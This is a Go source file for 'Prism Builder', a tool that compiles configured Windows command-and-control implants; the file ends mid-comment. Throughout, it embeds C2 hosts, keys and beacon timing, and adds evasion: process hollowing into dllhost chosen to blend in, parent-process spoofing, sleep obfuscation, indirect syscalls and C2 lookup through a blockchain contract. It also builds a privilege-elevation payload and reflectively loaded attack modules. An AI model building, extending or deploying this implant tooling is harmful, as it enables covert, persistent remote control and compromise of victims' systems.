package main

import (
	"crypto/rand"
	"crypto/sha256"
	"crypto/x509"
	"encoding/hex"
	"encoding/pem"
	"errors"
	"flag"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"sort"
	"strings"
	"time"
)

// Prism Builder — generates configured implant binaries.
//
// Modular build model:
//   --core-modules  comma-list of module names to statically compile into the
//                   implant core (default: "sysinfo"). Each module .c is
//                   compiled to a .o with -DPRISM_STATIC -DPRISM_MODULE_PREFIX=<name>_
//                   and linked into the implant binary; loader_load_static_all()
//                   registers them at runtime so TASK_RUN_MODULE finds them
//                   without a prior TASK_LOAD_MODULE round-trip.
//   --build-modules comma-list of module names to also build as standalone
//                   reflective-load DLLs for the teamserver to serve. Use the
//                   special value "all" to build every discovered module that
//                   isn't in --core-modules. Default: "" (skip DLL build).
//   --modules-dir   source tree of modules (default: ../modules).
//   --module-out-dir  where to drop generated DLLs (default: ../build/modules).
//
// Embeds C2 host, encryption key, sleep/jitter, kill date, geofencing,
// hollowing target, profile settings, and now the builtin-module table
// into the implant at compile time.

var modNameRe = regexp.MustCompile(`\.name\s*=\s*"([^"]+)"`)

type moduleEntry struct {
	name     string // MODULE_INFO.name value, used by loader_find
	category string // top-level group under modules-dir (elevation, recon, ...)
	srcPath  string // absolute path to the .c source
}

func main() {
	// C2 config
	host := flag.String("host", "", "C2 HTTPS host (required)")
	port := flag.Int("port", 443, "C2 HTTPS port")
	dnsDomain := flag.String("dns-domain", "", "DNS C2 domain (required)")
	sleep := flag.Int("sleep", 5000, "Beacon interval in milliseconds")
	jitter := flag.Int("jitter", 20, "Jitter percentage (0-100)")

	// Deployment
	format := flag.String("format", "exe", "Output format: exe or dll")
	arch := flag.String("arch", "x64", "Architecture: x64 or x86")
	// Default hollow target is dllhost. Standalone-launch testing
	// (see AGENTS.md "RunPE / hollowing specifics") showed that
	// svchost and runtimebroker fail loader init with 0xC0000142 when
	// launched outside their service/UWP activation context. Dllhost
	// (COM surrogate) runs cleanly per-user and blends with the many
	// legitimate dllhost instances on a typical session.
	target := flag.String("hollow", "dllhost", "Process hollowing target")
	output := flag.String("out", "implant.exe", "Output filename")

	// Kill date
	killDate := flag.String("kill-date", "", "Kill date in YYYY-MM-DD format (UTC)")

	// Geofencing
	geoLocale := flag.String("geo-locale", "", "Required locale (e.g. en-US)")
	geoTimezone := flag.String("geo-timezone", "", "Required timezone (e.g. Eastern Standard Time)")
	geoDomain := flag.String("geo-domain", "", "Required AD domain")

	// Evasion
	sleepObf := flag.Bool("sleep-obf", false, "Enable sleep obfuscation (Ekko-style, breaks in hollowed svchost)")
	spoofParent := flag.String("spoof-parent", "explorer.exe", "PPID spoof target")

	// Profile
	userAgent := flag.String("user-agent", "", "Custom User-Agent (default: random from pool)")

	// EVM blockchain resolution (optional — overrides hardcoded C2 at runtime)
	contractAddr := flag.String("contract", "", "EVM contract address for C2 resolution (hex, e.g. 0x1234...)")
	rpcHost := flag.String("rpc-host", "", "EVM JSON-RPC endpoint host (e.g. eth.llamarpc.com)")
	rpcPort := flag.Int("rpc-port", 443, "EVM JSON-RPC endpoint port")
	// Review #12 — chain id pin. 0 disables the check; non-zero is the
	// decimal chain id the implant will pin against. Read with the
	// `cast chain-id --rpc-url <RPC>` helper on the operator's box.
	evmChainID := flag.Uint64("evm-chain-id", 0, "EVM chain id the implant pins against (0 = no check). Match the chain you deploy the PrismC2 contract to.")

	// Build
	implantDir := flag.String("implant-dir", "../implant", "Path to implant source")
	modulesDir := flag.String("modules-dir", "../modules", "Path to module source tree")
	moduleOutDir := flag.String("module-out-dir", "../build/modules", "Where to drop built module DLLs")
	// --print-psk <file> writes the freshly generated PSK (lowercase hex,
	// 64 chars) to <file> for callers (build.bat) to consume. Stdout
	// still gets the human-readable banner; the file is the parseable
	// side-channel.
	printPSK := flag.String("print-psk", "", "Also write the generated PSK hex to this file (overwrites)")
	compiler := flag.String("compiler", "x86_64-w64-mingw32-gcc",
		"Compiler binary. For --toolchain=msvc this is the cl.exe path (auto-detected when blank). For --toolchain=xwin this is the clang-cl binary (auto-detected when blank).")
	strip := flag.Bool("strip", true, "Strip symbols from output")
	debug := flag.Bool("debug", false, "Debug build: define PRISM_DEBUG (enables trace logging to build/prism_trace.log + comms trace) and keep symbols")
	// Toolchain: "mingw" (MinGW gcc + Unix-style args), "msvc"
	// (cl.exe / link.exe through vcvars64.bat), or "xwin" (clang-cl +
	// llvm-ml64 + lld-link against a local xwin splat — cross-compiles
	// MSVC Windows binaries from macOS/Linux without any VS install).
	toolchain := flag.String("toolchain", defaultToolchain(),
		`Toolchain: "mingw", "msvc", or "xwin". Default is auto-detected from the host.`)
	vcvarsPath := flag.String("vcvars", "", "Path to vcvars64.bat (msvc toolchain). Auto-detected when blank.")
	xwinDir := flag.String("xwin-dir", "", "Root of the xwin splat (contains crt/ and sdk/). Defaults to $XWIN_HOME, then $HOME/xwin-out.")
	// TLS cert pin. --tls-cert loads the same .crt the teamserver serves and
	// embeds its leaf SHA-256. The implant then refuses any cert with a
	// different fingerprint, defeating the on-path attacker who otherwise
	// terminates TLS and reads the AES-GCM session.
	tlsCert := flag.String("tls-cert", "", "Path to teamserver TLS cert (PEM). Required. Build will refuse to start without it.")
	// --allow-insecure-tls is a documented backdoor for lab use only; the
	// implant bakes in a "permit any cert" flag and logs a loud warning.
	allowInsecureTLS := flag.Bool("allow-insecure-tls", false, "INSECURE: build with no cert pin. Never use in production.")

	// Modularity
	coreModules := flag.String("core-modules", "sysinfo,elev_pipe",
		"Comma-separated module names to statically compile into the implant core. "+
			"Pass \"\" to disable. See modules/module_interface.h for the static-link mechanism.")
	buildModules := flag.String("build-modules", "",
		"Comma-separated module names to also build as standalone reflective-load DLLs. "+
			"Use \"all\" to build every discovered module not in --core-modules. "+
			"Default: \"\" (skip DLL build).")

	flag.Parse()

	// Debug builds keep symbols (override --strip) so PRISM_DEBUG trace and
	// any crash .pdb are usable. Trace is compiled in ONLY when --debug is
	// passed — release builds never emit the trace path or log calls.
	if *debug {
		*strip = false
	}

	if *host == "" || *dnsDomain == "" {
		fmt.Fprintln(os.Stderr, "Error: --host and --dns-domain are required")
		flag.Usage()
		os.Exit(1)
	}
	if *compiler == "" {
		fmt.Fprintln(os.Stderr, "Error: --compiler is required (e.g. x86_64-w64-mingw32-gcc)")
		os.Exit(1)
	}
	toolchainLower := strings.ToLower(*toolchain)
	if _, err := exec.LookPath(*compiler); err != nil && !*allowInsecureTLS &&
		toolchainLower != "msvc" && toolchainLower != "cl" && toolchainLower != "xwin" {
		// Only fail on a missing compiler if the user actually asked us to
		// build (which happens further down). Soft-warn here so --help-style
		// invocations don't lie about it. Skip for MSVC (cl.exe is found via
		// vcvars64.bat) and xwin (clang-cl lives in the LLVM prefix, not PATH).
		fmt.Fprintf(os.Stderr, "[!] Compiler %q not on PATH: %v\n", *compiler, err)
	}

	// TLS cert pin (review finding #1, #23). We refuse to build without one
	// unless the operator explicitly opts in to the legacy "trust any cert"
	// mode.
	var certPin [32]byte
	certPinSet := false
	if *tlsCert != "" {
		pin, err := leafCertSHA256(*tlsCert)
		if err != nil {
			fatal("Failed to hash --tls-cert %q: %v", *tlsCert, err)
		}
		certPin = pin
		certPinSet = true
		fmt.Printf("    Cert pin:   %s (leaf SHA-256 of %s)\n", hex.EncodeToString(certPin[:]), *tlsCert)
	} else if *allowInsecureTLS {
		fmt.Fprintf(os.Stderr, "[!] WARNING: --allow-insecure-tls set; implant will accept ANY TLS certificate. MITM is trivial.\n")
	} else {
		fatal("--tls-cert is required (path to the teamserver PEM). Pass --allow-insecure-tls to bypass (NOT for production).")
	}

	_, _ = filepath.Abs(*implantDir)
	absModulesDir, _ := filepath.Abs(*modulesDir)

	// Generate AES-256 PSK
	psk := make([]byte, 32)
	if _, err := rand.Read(psk); err != nil {
		fatal("Failed to generate PSK: %v", err)
	}

	fmt.Printf("[*] Prism Builder\n")
	fmt.Printf("    C2 Host:    %s:%d\n", *host, *port)
	fmt.Printf("    DNS Domain: %s\n", *dnsDomain)
	fmt.Printf("    Sleep:      %dms (%d%% jitter)\n", *sleep, *jitter)
	fmt.Printf("    Format:     %s (%s)\n", *format, *arch)
	fmt.Printf("    Hollow:     %s\n", *target)
	fmt.Printf("    PSK:        %s\n", hex.EncodeToString(psk))

	// Side-channel: write the PSK to a file (if requested) so build scripts
	// can consume it without scraping stdout. Lowercase hex, 64 chars,
	// newline-terminated.
	if *printPSK != "" {
		if err := os.WriteFile(*printPSK, []byte(hex.EncodeToString(psk)+"\n"), 0644); err != nil {
			fatal("Failed to write --print-psk file %q: %v", *printPSK, err)
		}
	}

	if *contractAddr != "" {
		fmt.Printf("    EVM:        %s via %s:%d\n", *contractAddr, *rpcHost, *rpcPort)
	}

	// ---- Discover available modules --------------------------------------
	modules, err := scanModules(absModulesDir)
	if err != nil {
		fatal("Scanning modules: %v", err)
	}
	fmt.Printf("    Discovered %d module sources under %s\n", len(modules), absModulesDir)

	coreList := splitCSV(*coreModules)
	buildList := splitCSV(*buildModules)
	if *buildModules == "all" {
		buildList = buildList[:0]
		for _, m := range modules {
			if !contains(coreList, m.name) {
				buildList = append(buildList, m.name)
			}
		}
	}

	// Validate names against the discovered map so we fail fast on a typo.
	for _, n := range coreList {
		if _, ok := modules[n]; !ok {
			fatal("--core-modules: unknown module %q (run with -v to list available)", n)
		}
	}
	for _, n := range buildList {
		if _, ok := modules[n]; !ok {
			fatal("--build-modules: unknown module %q", n)
		}
	}

	if len(coreList) > 0 {
		fmt.Printf("    Core modules (static):   %s\n", strings.Join(coreList, ", "))
	}
	if len(buildList) > 0 {
		fmt.Printf("    Build modules (DLL):      %s\n", strings.Join(buildList, ", "))
	}

	if *arch == "x86" {
		*compiler = strings.Replace(*compiler, "x86_64", "i686", 1)
	}

	// ---- Generate build_config.h (implant runtime config) ----------------
	config := generateConfig(*host, *port, *dnsDomain, psk,
		*sleep, *jitter, *killDate,
		*geoLocale, *geoTimezone, *geoDomain,
		*sleepObf, *spoofParent, *userAgent, *target,
		*contractAddr, *rpcHost, *rpcPort,
		uint32(*evmChainID),
		certPin, certPinSet, *allowInsecureTLS)

	configPath := filepath.Join(*implantDir, "src", "core", "build_config.h")
	if err := os.WriteFile(configPath, []byte(config), 0644); err != nil {
		fatal("Failed to write config: %v", err)
	}
	defer os.Remove(configPath)
	fmt.Printf("[*] Config written to %s\n", configPath)

	// ---- Generate prism_builtin_modules.c (registration table) -----------
	builtinPath := filepath.Join(*implantDir, "src", "loader", "prism_builtin_modules.c")
	if err := os.WriteFile(builtinPath, []byte(generateBuiltinModules(coreList, modules)), 0644); err != nil {
		fatal("Failed to write builtin modules file: %v", err)
	}
	fmt.Printf("[*] Builtin module table written to %s (%d entries)\n", builtinPath, len(coreList))
	if len(coreList) == 0 {
		fmt.Printf("    (no static modules — TASK_RUN_MODULE will require prior TASK_LOAD_MODULE)\n")
	}

	// ---- Compile each core module to a .o with its own prefix ------------
	tmpDir, err := os.MkdirTemp("", "prism-build-")
	if err != nil {
		fatal("Temp dir: %v", err)
	}
	defer os.RemoveAll(tmpDir)

	tc, err := newToolchain(*toolchain, *compiler, *vcvarsPath, *xwinDir)
	if err != nil {
		fatal("Toolchain init: %v", err)
	}
	fmt.Printf("    Toolchain:  %s\n", tc.name())

	moduleIncludeArgs := tc.commonFlags()
	moduleIncludeArgs = append(moduleIncludeArgs,
		"-I"+filepath.Join(*implantDir, "include"),
		"-I"+absModulesDir)

	// ---- Build elevsrv payload EXE and emit elevsrv_blob.h --------------
	elevsrvSrc := filepath.Join(absModulesDir, "elevation", "elevsrv", "elevsrv.c")
	elevsrvBlobPath := filepath.Join(*implantDir, "include", "elevsrv_blob.h")
	var elevsrvBytes []byte
	if contains(coreList, "elev_pipe") || contains(buildList, "elev_pipe") {
		elevsrvObj := filepath.Join(tmpDir, "elevsrv"+tc.objExt())
		evCompile := append([]string{}, moduleIncludeArgs...)
		evCompile = append(evCompile, tc.compileOnlyFlag()...)
		evCompile = append(evCompile, tc.outputObjFlag(elevsrvObj)...)
		evCompile = append(evCompile, elevsrvSrc)
		fmt.Printf("[*] Compiling elevsrv payload -> elevsrv%s\n", tc.objExt())
		if err := tc.run(evCompile); err != nil {
			fatal("elevsrv compile failed: %v", err)
		}
		elevsrvExe := filepath.Join(tmpDir, "elevsrv.exe")
		evLink := tc.linkFlags(*strip, false)
		evLink = append(evLink, tc.linkOutFlag(elevsrvExe)...)
		evLink = append(evLink, elevsrvObj)
		evLink = append(evLink, tc.systemLibs()...)
		if laf, ok := tc.(linkAfterForwarder); ok {
			evLink = append(evLink, laf.linkAfterForward(*strip, false)...)
		}
		switch tc.(type) {
		case *msvcToolchain:
			evLink = append(evLink, "/ENTRY:elevsrv_entry")
		case *xwinToolchain:
			// Same flag shape as MSVC: /ENTRY lands after the /link
			// separator and goes to lld-link.
			evLink = append(evLink, "/ENTRY:elevsrv_entry")
		case *mingwToolchain:
			evLink = append(evLink, "-e", "elevsrv_entry")
		}
		fmt.Printf("[*] Linking elevsrv payload -> elevsrv.exe\n")
		if err := tc.run(evLink); err != nil {
			fatal("elevsrv link failed: %v", err)
		}
		elevsrvBytes, err = os.ReadFile(elevsrvExe)
		if err != nil {
			fatal("reading elevsrv.exe: %v", err)
		}
		fmt.Printf("[*] elevsrv payload: %d bytes\n", len(elevsrvBytes))
	}
	if err := os.WriteFile(elevsrvBlobPath, []byte(generateElevsrvBlob(elevsrvBytes)), 0644); err != nil {
		fatal("writing elevsrv_blob.h: %v", err)
	}

	var coreObjFiles []string
	for _, name := range coreList {
		m := modules[name]
		objPath := filepath.Join(tmpDir, name+tc.objExt())
		coreArgs := append([]string{}, moduleIncludeArgs...)
		coreArgs = tc.addPrefixFlags(coreArgs, name)
		coreArgs = append(coreArgs, tc.compileOnlyFlag()...)
		coreArgs = append(coreArgs, tc.outputObjFlag(objPath)...)
		coreArgs = append(coreArgs, m.srcPath)
		fmt.Printf("[*] Compiling core module %s -> %s%s\n", name, name, tc.objExt())
		if err := tc.run(coreArgs); err != nil {
			fatal("Core module %s failed: %v", name, err)
		}
		coreObjFiles = append(coreObjFiles, objPath)
	}

	// ---- Compile the implant itself --------------------------------------
	sources := []string{
		"src/main.c", "src/core/crypto.c", "src/core/buffer.c", "src/core/task.c",
		"src/core/elev.c",
		"src/core/sleep_obf.c", "src/core/syscalls.c",
		"src/core/spoof.c", "src/core/profile.c", "src/core/geofence.c",
		"src/core/resolve.c",
		"src/core/evm.c",
		"src/comms/https.c", "src/comms/dns.c",
		"src/loader/reflective.c", "src/loader/runpe.c", "src/loader/manual_map.c",
		"src/loader/prism_builtin_modules.c",
		"src/evasion/evasion.c",
	}

	// Each source is compiled to a separate .obj in tmpDir, then the link
	// step pulls them all together. This matches how MSVC requires separate
	// cl.exe + link.exe invocations, and it's straightforward for MinGW too.
	implantObjFiles := make([]string, 0, len(sources))
	for _, src := range sources {
		objPath := filepath.Join(tmpDir, "implant_"+filepath.Base(src)+tc.objExt())
		compileArgs := append([]string{}, moduleIncludeArgs...)
		compileArgs = append(compileArgs, "-DPRISM_BUILD_CONFIG")
		if *debug {
			compileArgs = append(compileArgs, "-DPRISM_DEBUG")
		}
		if *format == "dll" {
			compileArgs = append(compileArgs, "-DPRISM_DLL")
		}
		compileArgs = append(compileArgs, tc.compileOnlyFlag()...)
		compileArgs = append(compileArgs, tc.outputObjFlag(objPath)...)
		compileArgs = append(compileArgs, filepath.Join(*implantDir, src))
		fmt.Printf("[*] Compiling %s\n", src)
		if err := tc.run(compileArgs); err != nil {
			fatal("%s failed: %v", src, err)
		}
		implantObjFiles = append(implantObjFiles, objPath)
	}

	// ---- Assemble the indirect-syscall stub (.asm) -----------------------
	// MASM-family only: ml64.exe (msvc) or llvm-ml64 (xwin). MinGW would
	// need a gas port — for now mingw builds link against a C fallback in
	// syscalls.c that returns STATUS_UNSUCCESSFUL, causing the R/W
	// wrappers to fall back to the kernel32 ReadProcessMemory /
	// WriteProcessMemory stubs.
	if asm, ok := tc.(asmAssembler); ok {
		asmSrc := filepath.Join(*implantDir, "src", "core", "syscall_stub.asm")
		asmObj := filepath.Join(tmpDir, "implant_syscall_stub.obj")
		fmt.Printf("[*] Assembling src/core/syscall_stub.asm\n")
		if err := asm.compileAsm(asmSrc, asmObj); err != nil {
			fatal("syscall_stub.asm failed: %v", err)
		}
		implantObjFiles = append(implantObjFiles, asmObj)
	}

	// ---- Link the implant ------------------------------------------------
	if *format == "dll" && !strings.HasSuffix(*output, ".dll") {
		*output = strings.TrimSuffix(*output, filepath.Ext(*output)) + ".dll"
	}

	linkArgs := tc.linkFlags(*strip, *format == "dll")
	linkArgs = append(linkArgs, tc.linkOutFlag(*output)...)
	linkArgs = append(linkArgs, implantObjFiles...)
	linkArgs = append(linkArgs, coreObjFiles...)
	linkArgs = append(linkArgs, tc.systemLibs()...)
	// For MSVC, append link-only flags after the /link separator.
	if tc2, ok := tc.(linkAfterForwarder); ok {
		linkArgs = append(linkArgs, tc2.linkAfterForward(*strip, *format == "dll")...)
	}

	fmt.Printf("[*] Linking %s with %s...\n", *output, tc.name())
	if err := tc.run(linkArgs); err != nil {
		fatal("Link failed: %v", err)
	}

	info, err := os.Stat(*output)
	if err != nil {
		fatal("Output not found: %v", err)
	}

	fmt.Printf("[+] Implant build successful!\n")
	fmt.Printf("    Output: %s (%d bytes)\n", *output, info.Size())
	fmt.Printf("    PSK:    %s\n", hex.EncodeToString(psk))
	fmt.Printf("\n    Use this PSK when starting the teamserver:\n")
	fmt.Printf("    ./prism-server --domain %s --psk %s\n", *dnsDomain, hex.EncodeToString(psk))

	if *killDate != "" {
		fmt.Printf("    Kill date: %s UTC\n", *killDate)
	}
	if *geoLocale != "" || *geoTimezone != "" || *geoDomain != "" {
		fmt.Printf("    Geofence: locale=%q tz=%q domain=%q\n", *geoLocale, *geoTimezone, *geoDomain)
	}

	// ---- Build standalone DLLs for the teamserver ------------------------
	if len(buildList) > 0 {
		fmt.Printf("[*] Building %d module DLLs into %s\n", len(buildList), *moduleOutDir)
		success := 0
		var failed []string
		for _, name := range buildList {
			m := modules[name]
			outSubdir := filepath.Join(*moduleOutDir, m.category, m.name)
			if err := os.MkdirAll(outSubdir, 0750); err != nil {
				fmt.Fprintf(os.Stderr, "[!] %s: mkdir failed: %v\n", name, err)
				failed = append(failed, name)
				continue
			}
			dllPath := filepath.Join(outSubdir, m.name+".dll")
			dllArgs := append([]string{}, moduleIncludeArgs...)
			dllArgs = append(dllArgs, tc.linkFlags(*strip, true)...)
			dllArgs = append(dllArgs, tc.linkOutFlag(dllPath)...)
			// /Fo:obj is the per-source obj output. For DLLs we want
			// compile+link in one shot, so we don't pass /c — the /LD
			// flag tells cl.exe to invoke link.exe with /DLL after the
			// compile.
			dllArgs = append(dllArgs, tc.outputObjFlag(filepath.Join(tmpDir, "dll_"+name+tc.objExt()))...)
			dllArgs = append(dllArgs, m.srcPath)
			dllArgs = append(dllArgs, tc.systemLibs()...)
			if tc2, ok := tc.(linkAfterForwarder); ok {
				dllArgs = append(dllArgs, tc2.linkAfterForward(*strip, true)...)
			}
			if err := tc.run(dllArgs); err != nil {
				fmt.Fprintf(os.Stderr, "[!] %s: build failed: %v\n", name, err)
				failed = append(failed, name)
				continue
			}
			fi, _ := os.Stat(dllPath)
			if fi == nil {
				fmt.Fprintf(os.Stderr, "[!] %s: link reported success but output is missing\n", name)
				failed = append(failed, name)
				continue
			}
			fmt.Printf("    [+] %s.dll (%d bytes) -> %s\n", name, fi.Size(), dllPath)
			success++
		}
		fmt.Printf("[+] Built %d/%d module DLLs", success, len(buildList))
		if len(failed) > 0 {
			fmt.Printf(" (failed: %s)", strings.Join(failed, ", "))
		}
		fmt.Println()
	}

	fmt.Printf("\n[i] Note: %s was regenerated. Run `git checkout -- %s` to restore the empty baseline for manual CMake builds.\n",
		builtinPath, builtinPath)
}

// scanModules walks modules-dir for *.c sources and extracts each module's
// self-reported MODULE_INFO.name. The first `.name = "X"` match wins, which
// corresponds to the g_info struct at the top of every module source.
func scanModules(modulesDir string) (map[string]*moduleEntry, error) {
	out := map[string]*moduleEntry{}
	var paths []string
	err := filepath.Walk(modulesDir, func(path string, info os.FileInfo, err error) error {
		if err != nil {
			return err
		}
		if info.IsDir() {
			return nil
		}
		if !strings.HasSuffix(path, ".c") {
			return nil
		}
		paths = append(paths, path)
		return nil
	})
	if err != nil {
		return nil, err
	}
	sort.Strings(paths) // deterministic; dir-matching file sorts before _all variant

	for _, p := range paths {
		name, err := extractModuleName(p)
		if err != nil || name == "" {
			continue
		}
		// Determine category = the directory directly under modules-dir.
		rel, _ := filepath.Rel(modulesDir, p)
		parts := strings.Split(filepath.ToSlash(rel), "/")
		category := parts[0]
		if len(parts) < 2 {
			category = "misc"
		}

		// If we've already seen this name, prefer the source file whose
		// basename equals <name>.c (handles byovd.c vs byovd_all.c).
		if existing, ok := out[name]; ok {
			wantBase := name + ".c"
			if filepath.Base(existing.srcPath) != wantBase && filepath.Base(p) == wantBase {
				out[name] = &moduleEntry{name: name, category: category, srcPath: p}
			}
			continue
		}
		out[name] = &moduleEntry{name: name, category: category, srcPath: p}
	}
	return out, nil
}

func extractModuleName(path string) (string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return "", err
	}
	// Only scan the first 8KB so we don't waste time on large modules.
	end := len(data)
	if end > 8192 {
		end = 8192
	}
	head := data[:end]
	m := modNameRe.FindSubmatch(head)
	if len(m) < 2 {
		return "", nil
	}
	return string(m[1]), nil
}

func generateBuiltinModules(coreList []string, modules map[string]*moduleEntry) string {
	var b strings.Builder
	b.WriteString("/*\n")
	b.WriteString(" * prism_builtin_modules.c — generated by Prism Builder.\n")
	b.WriteString(" * DO NOT EDIT BY HAND. Re-run builder with --core-modules to regenerate.\n")
	b.WriteString(" * Baseline (empty) version is committed for manual CMake builds;\n")
	b.WriteString(" * `git checkout -- src/loader/prism_builtin_modules.c` restores it.\n")
	b.WriteString(" */\n\n")
	b.WriteString("#include \"../../include/prism.h\"\n\n")

	if len(coreList) == 0 {
		b.WriteString("void loader_load_static_all(void) { /* no static modules */ }\n")
		return b.String()
	}

	for _, name := range coreList {
		m, ok := modules[name]
		if !ok {
			continue
		}
		_ = m
		fmt.Fprintf(&b, "extern MODULE_INFO* WINAPI %s_ModuleGetInfo(void);\n", name)
		fmt.Fprintf(&b, "extern DWORD        WINAPI %s_ModuleEntry(PBYTE, DWORD, PBYTE*, DWORD*);\n", name)
		fmt.Fprintf(&b, "extern void         WINAPI %s_ModuleCleanup(PBYTE);\n\n", name)
	}

	b.WriteString("static const struct {\n")
	b.WriteString("    PFN_MODULE_GETINFO  getinfo;\n")
	b.WriteString("    PFN_MODULE_ENTRY    entry;\n")
	b.WriteString("    PFN_MODULE_CLEANUP  cleanup;\n")
	b.WriteString("} g_static_modules[] = {\n")
	for _, name := range coreList {
		fmt.Fprintf(&b, "    { %s_ModuleGetInfo, %s_ModuleEntry, %s_ModuleCleanup },\n", name, name, name)
	}
	b.WriteString("};\n\n")

	b.WriteString("void loader_load_static_all(void) {\n")
	b.WriteString("    for (DWORD i = 0; i < sizeof(g_static_modules) / sizeof(g_static_modules[0]); i++) {\n")
	b.WriteString("        MODULE_INFO* info = g_static_modules[i].getinfo();\n")
	b.WriteString("        if (!info) continue;\n\n")
	b.WriteString("        LOADED_MODULE* mod = (LOADED_MODULE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(*mod));\n")
	b.WriteString("        if (!mod) continue;\n")
	b.WriteString("        mod->entry   = g_static_modules[i].entry;\n")
	b.WriteString("        mod->cleanup = g_static_modules[i].cleanup;\n")
	b.WriteString("        mod->getinfo = g_static_modules[i].getinfo;\n")
	b.WriteString("        strncpy(mod->name, info->name, MAX_MODULE_NAME - 1);\n")
	b.WriteString("        mod->name[MAX_MODULE_NAME - 1] = 0;\n")
	b.WriteString("        loader_add(mod);\n")
	b.WriteString("    }\n")
	b.WriteString("}\n")
	return b.String()
}

// generateElevsrvBlob emits elevsrv_blob.h: the elevsrv payload EXE bytes as
// a static const array, consumed (and manual-mapped into the elevated host)
// by the elev_pipe core module. Zero-length (with a single placeholder byte
// and g_elevsrv_len=0) when elev_pipe is not a core module — elev_pipe.c's
// g_elevsrv_len==0 guard then refuses to run.
func generateElevsrvBlob(bytes []byte) string {
	var b strings.Builder
	b.WriteString("#ifndef ELEVSRV_BLOB_H\n#define ELEVSRV_BLOB_H\n")
	b.WriteString("#include <windows.h>\n\n")
	b.WriteString("static const BYTE g_elevsrv[] = {\n")
	const perLine = 16
	for i := 0; i < len(bytes); i += perLine {
		end := i + perLine
		if end > len(bytes) {
			end = len(bytes)
		}
		b.WriteString("    ")
		for j := i; j < end; j++ {
			fmt.Fprintf(&b, "0x%02x,", bytes[j])
			if j < end-1 {
				b.WriteByte(' ')
			}
		}
		b.WriteByte('\n')
	}
	if len(bytes) == 0 {
		b.WriteString("    0x00\n")
	}
	b.WriteString("};\n\n")
	fmt.Fprintf(&b, "static const DWORD g_elevsrv_len = %d;\n", len(bytes))
	b.WriteString("#endif\n")
	return b.String()
}

func generateConfig(host string, port int, dnsDomain string, psk []byte,
	sleepMs, jitterPct int, killDate string,
	geoLocale, geoTimezone, geoDomain string,
	sleepObf bool, spoofParent, userAgent, hollowTarget string,
	contractAddr, rpcHost string, rpcPort int,
	evmChainID uint32,
	certPin [32]byte, certPinSet bool, allowInsecureTLS bool) string {

	// Format PSK as C byte array
	var pskBytes []string
	for _, b := range psk {
		pskBytes = append(pskBytes, fmt.Sprintf("0x%02X", b))
	}
	pskStr := strings.Join(pskBytes, ", ")

	// Cert pin: 32 bytes, all-zero when not set. The implant's verify_cert_pin
	// treats all-zero as "no pin configured" and falls back to the
	// `insecureTlsOk` flag (default 0, refuses to beacon). Review #1, #23.
	var pinBytes []string
	for _, b := range certPin {
		pinBytes = append(pinBytes, fmt.Sprintf("0x%02X", b))
	}
	pinStr := strings.Join(pinBytes, ", ")

	insecureVal := 0
	if allowInsecureTLS {
		insecureVal = 1
	}
	pinSetVal := 0
	if certPinSet {
		pinSetVal = 1
	}

	// Parse kill date to epoch
	var killEpoch uint64
	if killDate != "" {
		t, err := time.Parse("2006-01-02", killDate)
		if err != nil {
			fatal("Invalid kill date format (use YYYY-MM-DD): %v", err)
		}
		killEpoch = uint64(t.Unix())
	}

	sleepObfVal := 0
	if sleepObf {
		sleepObfVal = 1
	}

	if userAgent == "" {
		userAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
	}

	return fmt.Sprintf(`// Auto-generated by Prism Builder — do not edit
#ifndef BUILD_CONFIG_H
#define BUILD_CONFIG_H

#define CFG_HTTPS_HOST       L"%s"
#define CFG_HTTPS_PORT       %d
#define CFG_DNS_DOMAIN       "%s"
#define CFG_SLEEP_MS         %d
#define CFG_JITTER_PCT       %d
#define CFG_USER_AGENT       L"%s"

#define CFG_PSK              {%s}

#define CFG_CHECKIN_URI      L"/api/v1/status"
#define CFG_TASK_URI         L"/api/v1/tasks"
#define CFG_RESULT_URI       L"/api/v1/results"
#define CFG_MODULE_URI       L"/api/v1/modules"

#define CFG_KILL_DATE        %dULL
#define CFG_GEO_LOCALE       "%s"
#define CFG_GEO_TIMEZONE     "%s"
#define CFG_GEO_DOMAIN       L"%s"

#define CFG_SLEEP_OBF        %d
#define CFG_SPOOF_PARENT     "%s"
#define CFG_HOLLOW_TARGET    "%s"

#define CFG_EVM_CONTRACT     "%s"
#define CFG_EVM_RPC_HOST     L"%s"
#define CFG_EVM_RPC_PORT     %d
#define CFG_EVM_CHAIN_ID     %dU

// TLS cert pin: zeroed unless --tls-cert was provided. insecureTlsOk must
// match the builder's --allow-insecure-tls flag, or the implant refuses to
// beacon (defence-in-depth: an operator cannot silently flip the legacy
// "trust any cert" mode without a rebuild).
#define CFG_CERT_PIN         {%s}
#define CFG_CERT_PIN_SET     %d
#define CFG_INSECURE_TLS_OK  %d

#endif // BUILD_CONFIG_H
`,
		host, port, dnsDomain, sleepMs, jitterPct, userAgent,
		pskStr,
		killEpoch, geoLocale, geoTimezone, geoDomain,
		sleepObfVal, spoofParent, hollowTarget,
		contractAddr, rpcHost, rpcPort, evmChainID,
		pinStr, pinSetVal, insecureVal)
}

// leafCertSHA256 returns the SHA-256 of the leaf certificate in a PEM file.
// The implant pins against the *leaf*, not the whole chain — chain
// validation is intentionally skipped on the implant side to make
// self-signed C2 certs work, but the leaf pin still defeats an on-path
// attacker who can present *any* other cert.
func leafCertSHA256(path string) ([32]byte, error) {
	var zero [32]byte
	data, err := os.ReadFile(path)
	if err != nil {
		return zero, err
	}
	// Try PEM first; if it's a DER blob, fall through to x509.ParseCertificate.
	for {
		var block *pem.Block
		block, data = pem.Decode(data)
		if block == nil {
			return zero, errors.New("no PEM block found in cert file")
		}
		if block.Type != "CERTIFICATE" {
			continue
		}
		cert, err := x509.ParseCertificate(block.Bytes)
		if err != nil {
			return zero, fmt.Errorf("parse leaf cert: %w", err)
		}
		_ = cert // parsed only for chain-validation; we hash the DER bytes below
		// Hash the *raw* DER — same bytes the implant will receive over
		// WinHttpQueryOption(WINHTTP_OPTION_SERVER_CERT_CONTEXT) ->
		// pCert->pbCertEncoded.
		return sha256.Sum256(block.Bytes), nil
	}
}

func runCompiler(cc string, args []string) error {
	cmd := exec.Command(cc, args...)
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	return cmd.Run()
}

// defaultToolchain picks a sensible default based on the host OS. Windows
// hosts default to MSVC (cl.exe is bundled with Visual Studio Build Tools);
// non-Windows hosts (cross-compile) default to xwin (clang-cl + llvm-ml64
